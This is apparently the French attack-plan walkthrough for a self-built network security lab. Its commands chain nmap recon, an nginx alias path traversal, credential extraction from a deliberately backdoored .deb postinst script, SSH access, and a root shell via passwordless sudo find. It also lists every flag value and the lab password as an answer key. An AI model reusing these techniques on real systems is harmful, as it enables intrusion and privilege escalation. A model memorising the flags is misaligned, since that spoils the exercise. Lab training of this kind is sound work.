# Partie 2 - Plan d'attaque

Cette partie decrit la recuperation des trois flags depuis le poste attaquant (VLAN users).
Les commandes se lancent depuis le conteneur `attacker` :

```
make shell-attacker
cd /opt/attack
```

Les scripts automatises correspondants sont dans `attack/`. Pour tout enchainer : `make attack`
(echoue si l'un des trois flags n'est pas obtenu).

![Chaine d'attaque](schemas/out/chaine-attaque.png)

## Etape 1 - Reconnaissance reseau

Script : `attack/01_recon.sh`

```
nmap -sn 10.10.100.0/24
nmap -sV -p- --open 10.10.100.10 10.10.100.20
```

Resultat attendu : le serveur web (80/tcp) et le bastion SSH (22/tcp) sont decouverts dans la DMZ.
Ce balayage genere un pic de flux rejetes par VyOS et de reponses 4xx, visible dans Grafana.

## Etape 2 - Exploration du service web

Script : `attack/02_enum_web.sh`

```
curl -s http://10.10.100.10/
gobuster dir -u http://10.10.100.10 -w wordlist.txt      # ou repli curl
curl -s http://10.10.100.10/repo/
curl -s http://10.10.100.10/files/
```

On decouvre :

- le depot `/repo/` qui liste le paquet `apt-helper_1.0_all.deb` ;
- le partage `/files/` dont les notes mentionnent un dossier `secret` voisin.

## Etape 3 - Exploitation web

Script : `attack/03_exploit_web.sh`

### 3a. Path traversal (mauvaise config alias)

```
curl -s "http://10.10.100.10/files../secret/creds.txt"
```

Le fichier contient le **flag 1** et le compte du bastion, mais plus son mot de passe :

```
flag{gl4ce_alias_tr4versal_dmz}
user     : deploy
password : retire de ce fichier, il est desormais embarque dans le paquet
           apt-helper du depot /repo/ (script de post-installation)
```

La variante encodee `/files%2e%2e/secret/creds.txt` fonctionne aussi (nginx decode l'URI).

### 3b. Analyse du paquet backdoore

```
curl -s -o apt-helper.deb http://10.10.100.10/repo/apt-helper_1.0_all.deb
dpkg-deb -e apt-helper.deb ./control
cat ./control/postinst
```

Le script `postinst` contient les identifiants en dur (compromission de chaine
d'approvisionnement) :

```
DEPLOY_USER="deploy"
DEPLOY_PASS="S3rv1ceD3ploy2026"
```

Le script `03_exploit_web.sh` les extrait et les transmet a l'etape 4 via `/tmp/ctf-attack.env`.

## Etape 4 - Acces au bastion et elevation de privileges

Script : `attack/04_bastion.sh`

### 4a. Connexion SSH (flag 2)

```
ssh deploy@10.10.100.20       # mot de passe : S3rv1ceD3ploy2026
cat ~/flag.txt
```

```
flag{feu_ssh_creds_fuit3es}
```

### 4b. Privesc via sudo find (flag 3)

Le compte `deploy` peut lancer `find` en root sans mot de passe :

```
sudo -l
sudo find /root -maxdepth 1 -name flag -exec cat {} \;
```

ou, pour obtenir un shell root complet :

```
sudo find . -maxdepth 0 -exec /bin/sh \;
cat /root/flag
```

```
flag{guerrier_r00t_sud0_sans_mdp}
```

## Recapitulatif des flags

| Flag | Valeur | Obtention |
|------|--------|-----------|
| 1 | `flag{gl4ce_alias_tr4versal_dmz}` | path traversal nginx |
| 2 | `flag{feu_ssh_creds_fuit3es}` | SSH avec les identifiants du paquet |
| 3 | `flag{guerrier_r00t_sud0_sans_mdp}` | privesc sudo find |
